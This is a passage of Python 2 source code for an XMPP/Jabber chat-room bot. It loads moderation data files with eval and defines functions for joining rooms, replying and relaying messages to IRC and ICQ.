    GBANDO = eval(read_file(GBANDO_FILE))
except:
    pass	
######################################################
######################################################
BANJID = {}
BANJID_FILEX = 'data/BadJid.py'
db_file(BANJID_FILEX, dict)
try:
    BANJID = eval(read_file(BANJID_FILEX))
except: pass
GBANJID = {}
GBANJID_FILEX = 'data/GBadJid.py'
db_file(GBANJID_FILEX, dict)
try:
    GBANJID = eval(read_file(GBANJID_FILEX))
except: pass
######################################################
######################################################
BANST = {}
STATUSBAD = 'data/BadSt.py'
db_file(STATUSBAD, dict)
try:
    BANST = eval(read_file(STATUSBAD))
except: pass
GBANST = {}
GSTATUSBAD = 'data/GBadSt.py'
db_file(GSTATUSBAD, dict)
try:
    GBANST = eval(read_file(GSTATUSBAD))
except: pass
######################################################
######################################################
smart = {}
smart_FILE = 'data/BadMsg.py'
db_file(smart_FILE, dict)
try:
    smart = eval(read_file(smart_FILE))
except: pass
Gsmart = {}
Gsmart_FILE = 'data/GBadMsg.py'
db_file(Gsmart_FILE, dict)
try:
    Gsmart = eval(read_file(Gsmart_FILE))
except: pass
######################################################
######################################################
BADNICK = {}
BADNICK_FILE = 'data/BadNick.py'
db_file(BADNICK_FILE, dict)
try:
    BADNICK = eval(read_file(BADNICK_FILE))
except: pass
GBADNICK = {}
GBADNICK_FILE = 'data/GBadNick.py'
db_file(GBADNICK_FILE, dict)
try:
    GBADNICK = eval(read_file(GBADNICK_FILE))
except: pass
######################################################
######################################################
msgx = {}
msgx_FILE = 'data/MsgSy.py'
db_file(msgx_FILE, dict)
try:
    msgx = eval(read_file(msgx_FILE))
except: pass
Gmsgx = {}
Gmsgx_FILE = 'data/GMsgSy.py'
db_file(Gmsgx_FILE, dict)
try:
    Gmsgx = eval(read_file(Gmsgx_FILE))
except: pass
######################################################
######################################################
BADall = {}
BADall_FILE = 'data/BADall.py'
db_file(BADall_FILE, dict)
try:
    BADall = eval(read_file(BADall_FILE))
except: pass
GBADall = {}
GBADall_FILE = 'data/GBADall.py'
db_file(GBADall_FILE, dict)
try:
    GBADall = eval(read_file(GBADall_FILE))
except: pass
######################################################
######################################################						
						
CHMSG = {}
CHMSG_FILE = 'data/CHmsg.py'
db_file(CHMSG_FILE, dict)

try:
    CHMSG = eval(read_file(CHMSG_FILE))
except:
    pass
CHMSG1 = {}
CHMSG1_FILE = 'data/CHM.py'
db_file(CHMSG1_FILE, dict)

try:
    CHMSG1 = eval(read_file(CHMSG1_FILE))
except:
    pass
######################################################
######################################################
CHSTATUS = {}
CHSTATUS_FILE = 'data/CHstatus.py'
db_file(CHSTATUS_FILE, dict)

try:
    CHSTATUS = eval(read_file(CHSTATUS_FILE))
except:
    pass
CHSTATUS1 = {}
CHSTATUS1_FILE = 'data/CHS1.py'
db_file(CHSTATUS1_FILE, dict)

try:
    CHSTATUS1 = eval(read_file(CHSTATUS1_FILE))
except:
    pass
######################################################
######################################################
CHNICK = {}
CHNICK_FILE = 'data/CHnick.py'
db_file(CHNICK_FILE, dict)

try:
    CHNICK = eval(read_file(CHNICK_FILE))
except:
    pass
CHNICK1 = {}
CHNICK1_FILE = 'data/CHN1.py'
db_file(CHNICK1_FILE, dict)

try:
    CHNICK1 = eval(read_file(CHNICK1_FILE))
except:
    pass
######################################################
######################################################
MUC_MSG9 = {}

MUC_MSG9_FILE = 'data/newrep.py'
db_file(MUC_MSG9_FILE, dict)

try:
    MUC_MSG9 = eval(read_file(MUC_MSG9_FILE))
except:
    pass
######################################################
######################################################
xxx3 = {}

xxx3_FILE = 'data/OFF1.py'
db_file(xxx3_FILE, dict)

try:
    xxx3 = eval(read_file(xxx3_FILE))
except:
    pass
######################################################
######################################################
MUC_nickss = {}

MUC_nickss_FILE = 'data/nick5.py'
db_file(MUC_nickss_FILE, dict)

try:
    MUC_nickss = eval(read_file(MUC_nickss_FILE))
except:
    pass
######################################################
######################################################
White = {}
VERSHOW_LIMIT = {}

White_FILE = 'data/White.py'
db_file(White_FILE, dict)

try:
    White = eval(read_file(White_FILE))
except:
    pass
######################################################
######################################################	
Black1 = {}
VERSHOW1_LIMIT = {}

Black1_FILE = 'data/Black.py'
db_file(Black1_FILE, dict)

try:
    Black1 = eval(read_file(Black1_FILE))
except:
    pass	
######################################################
######################################################
VERSHOWR = {}
VERSHOW_LIMIT = {}

VERSHOWR_FILE = 'data/Vershow.py'
db_file(VERSHOWR_FILE, dict)

try:
    VERSHOWR = eval(read_file(VERSHOWR_FILE))
except:
    pass
######################################################
######################################################	

MUC_FCON = {}

MUC_FCONX_FILE = 'data/len.py'
db_file(MUC_FCONX_FILE, dict)

try:
    MUC_FCON = eval(read_file(MUC_FCONX_FILE))
except:
    pass	
######################################################
######################################################

MUC_FCON8 = {}

MUC_FCONX8_FILE = 'data/Flood.py'
db_file(MUC_FCONX8_FILE, dict)

try:
    MUC_FCON8 = eval(read_file(MUC_FCONX8_FILE))
except:
    pass	
######################################################
######################################################
MUC_MSG = {}

MUC_MSG_FILE = 'data/msg2.py'
db_file(MUC_MSG_FILE, dict)

try:
    MUC_MSG = eval(read_file(MUC_MSG_FILE))
except:
    pass	
######################################################
######################################################
MUC_adb = {}

MUC_adb_FILE = 'data/adb.py'
db_file(MUC_adb_FILE, dict)

try:
    MUC_adb = eval(read_file(MUC_adb_FILE))
except:
    pass	
######################################################
######################################################
MUC_rep = {}

MUC_rep_FILE = 'data/rep.py'
db_file(MUC_rep_FILE, dict)

try:
    MUC_rep = eval(read_file(MUC_rep_FILE))
except:
    pass	
######################################################
######################################################
MUC_answer = {}

MUC_answer_FILE = 'data/answer.py'
db_file(MUC_answer_FILE, dict)

try:
    MUC_answer = eval(read_file(MUC_answer_FILE))
except:
    pass	
######################################################
######################################################
MUC_speed = {}

MUC_speed_FILE = 'data/speed.py'
db_file(MUC_speed_FILE, dict)

try:
    MUC_speed = eval(read_file(MUC_speed_FILE))
except:
    pass	
######################################################
######################################################
MUC_nick = {}

MUC_nick_FILE = 'data/nick6.py'
db_file(MUC_nick_FILE, dict)

try:
    MUC_nick = eval(read_file(MUC_nick_FILE))
except:
    pass	
######################################################
######################################################
MUC_res = {}

MUC_res_FILE = 'data/res.py'
db_file(MUC_res_FILE, dict)

try:
    MUC_res = eval(read_file(MUC_res_FILE))
except:
    pass		
######################################################
######################################################
MUC_status = {}

MUC_status_FILE = 'data/status2.py'
db_file(MUC_status_FILE, dict)

try:
    MUC_status = eval(read_file(MUC_status_FILE))
except:
    pass	
######################################################
######################################################
MUC_statusz = {}

MUC_statusz_FILE = 'data/status3.py'
db_file(MUC_statusz_FILE, dict)

try:
    MUC_statusz = eval(read_file(MUC_statusz_FILE))
except:
    pass
######################################################
######################################################
MUC_nickzz = {}

MUC_nickzz_FILE = 'data/nick4.py'
db_file(MUC_nickzz_FILE, dict)

try:
    MUC_nickzz = eval(read_file(MUC_nickzz_FILE))
except:
    pass
######################################################
######################################################
MUC_statusr = {}

MUC_statusr_FILE = 'data/status4.py'
db_file(MUC_statusr_FILE, dict)

try:
    MUC_statusr = eval(read_file(MUC_statusr_FILE))
except:
    pass	
######################################################
######################################################
MUC_nickz = {}

MUC_nickz_FILE = 'data/nick3.py'
db_file(MUC_nickz_FILE, dict)

try:
    MUC_nickz = eval(read_file(MUC_nickz_FILE))
except:
    pass	
######################################################
######################################################
MUC_nickr = {}

MUC_nickr_FILE = 'data/nick2.py'
db_file(MUC_nickr_FILE, dict)

try:
    MUC_nickr = eval(read_file(MUC_nickr_FILE))
except:
    pass		
######################################################
######################################################
FAST_JOIN = {}

FAST_JOIN_FILE = 'data/Fast_join.py'
db_file(FAST_JOIN_FILE, dict)

try:
    FAST_JOIN = eval(read_file(FAST_JOIN_FILE))
except:
    pass	
######################################################
######################################################
NONE_MSGXX = {}

NONE_MSGXX_FILE = 'data/None_msg.py'
db_file(NONE_MSGXX_FILE, dict)

try:
    NONE_MSGXX = eval(read_file(NONE_MSGXX_FILE))
except:
    pass	
######################################################
######################################################
SPACE_MSGX = {}

SPACE_MSGX_FILE = 'data/Space.py'
db_file(SPACE_MSGX_FILE, dict)

try:
    SPACE_MSGX = eval(read_file(SPACE_MSGX_FILE))
except:
    pass
######################################################
######################################################

MUC_SPAM2 = {}

MUC_SPAM2_FILE = 'data/spam2.py'
db_file(MUC_SPAM2_FILE, dict)

try:
    MUC_SPAM2 = eval(read_file(MUC_SPAM2_FILE))
except:
    pass
######################################################
######################################################	
ACCBYCONFFILE = {}
ACCBYCONF_FILE = 'data/acc.py'
db_file(ACCBYCONF_FILE, dict)

try:
    ACCBYCONFFILE = eval(read_file(ACCBYCONF_FILE))
except:
    pass
###	
GLOBACCESS = {}	
GLOBACCESS_FILE = 'rooms-data/master.py'	
db_file(GLOBACCESS_FILE, dict)
try:	
    GLOBACCESS = eval(read_file(GLOBACCESS_FILE))
except:
    pass
######################################################
######################################################
from os import path						 
 
def join(groupchat, nick, cljid):
        if path.getsize(NAWRS1_FILE) >= (OS_MaxSize*1000):			
         Print(""" 
         OS_Filter """, color6)	
         Print("""
         Large file size has been deleted\n""", color3)
         NAWRS1={}	
         write_file(NAWRS1_FILE, str(NAWRS1)) 
         to_admin("\n تم تصفير ملف فحص نسخ الزائرين لزيادة حجم الملف\n")	
        if not isinstance(groupchat, unicode):
                groupchat = groupchat.decode('utf-8','replace')
        BOT_NICK[groupchat] = nick
        if not GROUPCHATS.has_key(groupchat):
                GROUPCHATS[groupchat] = {}
        db, status, show = {}, statusz, 'chat'
        try: db=eval(read_file('rooms-data/chatroom.py'))
     #   except: pass
      #  try: 		
                #iii = 'rooms-data/'+groupchat+'/Details.py'
                #size = path.getsize(iii)			
                #if size >= (MaxSize*1000):
                      #  write_file(iii, '{}', 0)				
                    #    Print( """
                  #      *[%s]* / Details"""%(groupchat)	, color6)
                     #   Print("""
                    #    Large file size has been deleted\n""", color3)
                     #   to_admin("تم تصفير ملف التفاصيل الخاص بروم \n"+(groupchat)+"\n وذلك لزيادة حجم الملف")						
        except: pass           
        if cljid in db.keys() and groupchat in db[cljid].keys():
                status=statusz
                show= 'chat'
        p = domish.Element(('jabber:client', 'presence'))
        p['to'] = u'%s/%s' % (groupchat, nick)
        try:
                p.addElement('status').addContent(status)
                p.addElement('show').addContent('chat')
        except: pass
        p.addElement('x', 'http://jabber.org/protocol/muc').addElement('history').__setitem__('maxchars', '0')
        c4Ele1m = domish.Element(('http://jabber.org/protocol/caps', 'c'))
        c4Ele1m['node'] = 'http://jabbe=STRONG Bot'
        p.addChild(c4Ele1m) 		
        reactor.callFromThread(dd, p, CLIENTS[cljid])
        
def leave(groupchat, reason, cljid):
        p = domish.Element(('jabber:client', 'presence'))
        p['to'] = u'%s' % (groupchat)
        p['type'] = 'unavailable'
        p.addElement('status').addContent(reason)
        reactor.callFromThread(dd, p, CLIENTS[cljid])

def section(body, lenn, sys=0, mode=0):
        rep=''
        k=' '
        if not body.count(' '):
                return body[:lenn]
        s=body.split(' ')
        if sys:
                if body.count('.'):
                        s=body.split('.')
                        k='.'
                if body.count('\n'):
                        s=body.split('\n')
                        k='\n'
        for x in s:
                if len(rep+k+x)<lenn:
                        rep+=k+x
                else:
                        break
        return rep
        
pyk = None

def notice(nick, body):
        list = ts(420, body)
        for x in list:
                if hasattr(IRC, 'notice'):
                        IRC.notice(nick, x)


def ts(l, body):
        g = []
        s = ' '
        list = body.split(' ')
        if len(body)>1000 and body.count('. ')>10:
                list = body.split('. ')
                s = '. '
        temp = ''
        for x in list:
                x=x+s
                if len(temp+x)>l:
                        g.append(temp)
                        temp = ''
                temp+=x
        g.append(temp)
        g = [x[:l] for x in g]
        return g

LAST_REPLY = {}

def reply(type, source, body):
 try:
        global LAST_REPLY
        try:
                if len(LAST_REPLY)>21:
                        LAST_REPLY.clear()
                a = get_true_jid(source)
                if a in LAST_REPLY.keys() and body and LAST_REPLY[a]['b']==body:
                        if time.time()-LAST_REPLY[a]['t']<1.1:
                                LAST_REPLY[a]['n']+=1
                                if LAST_REPLY[a]['n']>=20: return
                        else:
                                LAST_REPLY[a]['n']=0
                else:
                        LAST_REPLY[a]={'t':time.time(),'n':1, 'b':body}
        except: pass
        INFMELODY['out']+=1
        body2 = ''
        blen = len(body)
        if type=='private':
                type='chat'
        if type=='public':
                type='groupchat'
        if not isinstance(body, unicode):
                body=body.decode('utf-8','replace')
        if blen>5000:
                list = ts(5000, body)
                body = list[0]
                body2 = (list[1] if len(list)>1 else str())
                if len(list)>2:
                        body2 += ' 10000 of ['+str(blen)+']'
        for x in body:
                try:
                        if ord(x)<32 and ord(x) not in [9, 10, 13]:
                                body=body.replace(x, str(ord(x)))
                except: pass

        if type == 'irc' or source[1]==IRC_NICK or source[1] in melody_CHAN:
                if len(body)>1200:
                        body=ts(1200, body)[0]
                body = body.replace('\n', '    ')
                old_b = body
                global IRC
                #print source
                if not hasattr(IRC, 'msg'): return
                if isinstance(body, unicode):
                        try:
                                body = body.encode('utf-8','replace')
                        except: return

                nick = source[0].split('!')[0]
                if 'MAFIA' in globals().keys() and source[0] in MAFIA.keys():
                        notice(nick, body)
                        return
                if source[1] != IRC_NICK:
                        if len(body)>250:
                                list = ts(420, body)
                                for x in list:
                                        IRC.notice(nick, x)
                        else:
                                IRC.msg(source[1], nick+': '+body)
                else:
                        IRC.msg(nick, body)
                return

        if source[0].isdigit():
                time.sleep(1.5)
                reactor.callFromThread(icqsxt, source[0], body)
        else:
                try:
                        jids=get_true_jid(source)
                        if jids.count('mrim.'):
                                time.sleep(1.5)
                except: pass
                message = domish.Element(('jabber:client','message'))
                message["type"] = type
                if type in ['groupchat','tochat']:
                                cnt=0				
                                msg_limit=896
                                maxcnt = int(len(body)/msg_limit) + 1
                                mmsg = body
								
                                while len(mmsg) > msg_limit:
                                 tmsg = u' %s…' % (mmsg[:msg_limit])
                                 cnt += 1
                                 msg(source[3], source[1], tmsg)
                                 mmsg = mmsg[msg_limit:]
                                 time.sleep(3)
                                tmsg = '%s' % (mmsg)							
                              							
                                msg(source[3], source[1], tmsg)

                else:
                                cnt=0				
                                msg_limit=896
                                maxcnt = int(len(body)/msg_limit) + 1
                                mmsg = body
								
                                while len(mmsg) > msg_limit:
                                 tmsg = u' %s…' % (mmsg[:msg_limit])
                                 cnt += 1
                                 msg(source[3], source[1]+'/'+source[2], tmsg)
                                 mmsg = mmsg[msg_limit:]
                                 time.sleep(3)
                                tmsg = '%s' % (mmsg)							
                              							
                                msg(source[3], source[1]+'/'+source[2], tmsg)
                reactor.callFromThread(dd, message, CLIENTS[source[3]])
        if isinstance(body, unicode):
                call_outgoing_message_handlers(get_true_jid(source), body, body)
        if body2 and not body2.isspace() and isinstance(body2, basestring):
                threading.Thread(None,reply,'reply_part_2'+str(INFMELODY['thr']),(('private' if type in ['public','groupchat'] else type),source,body2)).start()
 except: pass

 
TO_ROOM = {}
def to_room(body):
 global TO_ROOM
 global CLIENTS
 for x in [x for x in GROUPCHATS.keys()]:
  if x in xxx3:
   pass
  else:
   i=random.choice(CLIENTS.keys())
   msg(i, x, body)  						
def msg(cljid, jid, body):
        INFMELODY['out']+=1
        type = 'chat'
        if jid in GROUPCHATS:
                type = 'groupchat'
        if jid.isdigit():
                try:
                        reactor.callFromThread(icqsxt, jid, body)
                except: print 'Exception in msg'
        else:
                message = domish.Element(('jabber:client','message'))
                message["type"] = type
                message["to"] = jid
                message.addElement("body", "jabber:client", body)
                reactor.callFromThread(dd, message, CLIENTS[cljid])
        call_outgoing_message_handlers(jid, body, body)

def icqsxt(to, body):
        try: INFMELODY['tout'] += sys.getsizeof(body)
        except: pass
        global ICQ
        if hasattr(ICQ, 'sendMessage'):
                ICQ.sendMessage(to, [(body.encode('windows-1251','ignore'),"windows-1251")])
        
        
def dd(x, cl='', tim=0):
 if not cl: return
 if tim:
  time.sleep(tim)
 try: INFMELODY['tout'] += sys.getsizeof(x)
 except: pass
 if not hasattr(cl, 'send'):
  pass
 else:
  try: cl.send(x)
  except: print '- Enable send Xml\n'
def stage0(cljid):
 global INFMELODY
 for process in STAGE0_INIT:
  INFMELODY['thr'] += 1
  try: threading.Thread(None,process,'stage0_init'+str(INFMELODY['thr']),(cljid,)).start()
  except: pass

  
  

join_rooms={'test':0}
def load_rooms(cljid):
 join(romms, BoTNicK, cljid)
 if join_rooms['test']==0: 
  Print("StRoNg BoT [2022] \n Loading every thing and will start now \n filters is loaded \n commands is loaded \n the boss is loaded \n rooms is loaded\n started successfully \n StRoNg BoT [ 2022] powered by \n darsh & Al VaEroS \n  I'm join to: "+Room+"\n i'm ok !", color_green)
  join_rooms['test']+=1  
 f = 'rooms-data/chatroom.py'
 db = eval(read_file(f))
 if not cljid in db.keys() or not cljid in CLIENTS.keys():
  return
 for x in db[cljid]:
  join(x, DEFAULT_NICK, cljid)
def load_accox():      
 for x in range(1000):
  istr = str(x)
  a, b = GENERAL_CONFIG("Bot_jid"+istr), GENERAL_CONFIG("Bot_pass"+istr)
  if a and b:
   if a in CLIENTS.keys():
    continue
   reactor.callFromThread(MelodX, b, a)
        
 MelodX(Bot_pass,Bot_jid)
melody_CHAN = {}


def starts():   		
  load_accox()
	            	
